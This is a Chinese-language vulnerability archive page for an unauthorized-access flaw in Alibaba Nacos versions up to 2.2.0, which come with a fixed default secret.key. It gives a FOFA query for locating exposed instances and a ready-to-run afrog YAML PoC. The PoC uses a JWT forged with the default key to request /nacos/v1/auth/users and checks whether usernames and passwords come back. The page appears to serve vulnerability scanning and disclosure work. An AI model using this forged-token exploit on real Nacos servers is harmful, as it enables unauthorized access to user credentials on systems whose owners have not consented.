---
title: 'nacos-secret-default-key-unauth: Alibaba Nacos secret.key默认密钥 未授权访问漏洞'
cve: ''
severity: 高危
type: ''
vendor: alibaba
product: Alibaba Nacos
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nacos-secret-default-key-unauth.yaml
biupoc_url: https://poc.biu.life/ti/bL_yQ8ryTg-yqSi2Wqx6NkBchROJ5ImgHR8L0JAUOoCRUNE0JYm9X4Wb1Dhia_FWNXD69V5GjE3C-iqzFj4Zk4UgyjDSuOD0dE29FzaH_AjJMgadtnnu7N6hItfIngMnH3NCS8fOfIHtf8Z1qqU6
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cloud/Nacos-secret.key-%E9%BB%98%E8%AE%A4%E5%AF%86%E9%92%A5-%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2457838
- https://help.aliyun.com/zh/acsg/nacos-high-risk-vulnerability
- https://s1xhcl.github.io/2023/03/16/Nacos-%E8%BA%AB%E4%BB%BD%E8%AE%A4%E8%AF%81%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/
- https://www.anquanke.com/post/id/288930
- https://voidba.com/blog/Nacos%E9%BB%98%E8%AE%A4secret.key%20%E9%85%8D%E7%BD%AE%E4%B8%8D%E5%BD%93%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E
- https://nacos.io/zh-cn/blog/announcement-token-secret-key
- https://github.com/alibaba/nacos/releases/tag/2.2.0.1
- https://nacos.io/zh-cn/docs/v2/guide/user/auth.html
- https://github.com/fliggyaa/fscanpoc
---

# nacos-secret-default-key-unauth: Alibaba Nacos secret.key默认密钥 未授权访问漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bL_yQ8ryTg-yqSi2Wqx6NkBchROJ5ImgHR8L0JAUOoCRUNE0JYm9X4Wb1Dhia_FWNXD69V5GjE3C-iqzFj4Zk4UgyjDSuOD0dE29FzaH_AjJMgadtnnu7N6hItfIngMnH3NCS8fOfIHtf8Z1qqU6) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Alibaba Nacos
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Alibaba Nacos 使用了固定的secret.key默认密钥，导致攻击者可以构造请求获取敏感信息，导致未授权访问漏洞Alibaba Nacos <= 2.2.0fofa: app="NACOS"

## PoC

```yaml
id: nacos-secret-default-key-unauth

info:
  name: Alibaba Nacos secret.key默认密钥 未授权访问漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    Alibaba Nacos 使用了固定的secret.key默认密钥，导致攻击者可以构造请求获取敏感信息，导致未授权访问漏洞
    Alibaba Nacos <= 2.2.0
    fofa: app="NACOS"
  tags: nacos,unauth
  created: 2024/07/20

rules:
  r0:
    request:
      method: GET
      path: /nacos/v1/auth/users?accessToken=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJuYWNvcyIsImV4cCI6MTY5ODg5NDcyN30.feetKmWoPnMkAebjkNnyuKo6c21_hzTgu0dfNqbdpZQ&pageNo=1&pageSize=9
    expression: response.status == 200 && response.headers["content-type"].contains("application/json") && response.body.bcontains(b'"username":') && response.body.bcontains(b'"password":')
expression: r0()
```

独立文件：[`pocs/2025/2025_nacos-secret-default-key-unauth-alibaba-nacos-secret-key默认密钥-未授权访问漏洞.yaml`](../../pocs/2025/2025_nacos-secret-default-key-unauth-alibaba-nacos-secret-key默认密钥-未授权访问漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nacos-secret-default-key-unauth.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cloud/Nacos-secret.key-%E9%BB%98%E8%AE%A4%E5%AF%86%E9%92%A5-%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2457838
- https://help.aliyun.com/zh/acsg/nacos-high-risk-vulnerability
- https://s1xhcl.github.io/2023/03/16/Nacos-%E8%BA%AB%E4%BB%BD%E8%AE%A4%E8%AF%81%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/
- https://www.anquanke.com/post/id/288930
- https://voidba.com/blog/Nacos%E9%BB%98%E8%AE%A4secret.key%20%E9%85%8D%E7%BD%AE%E4%B8%8D%E5%BD%93%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E
- https://nacos.io/zh-cn/blog/announcement-token-secret-key
- https://github.com/alibaba/nacos/releases/tag/2.2.0.1
- https://nacos.io/zh-cn/docs/v2/guide/user/auth.html
- https://github.com/fliggyaa/fscanpoc
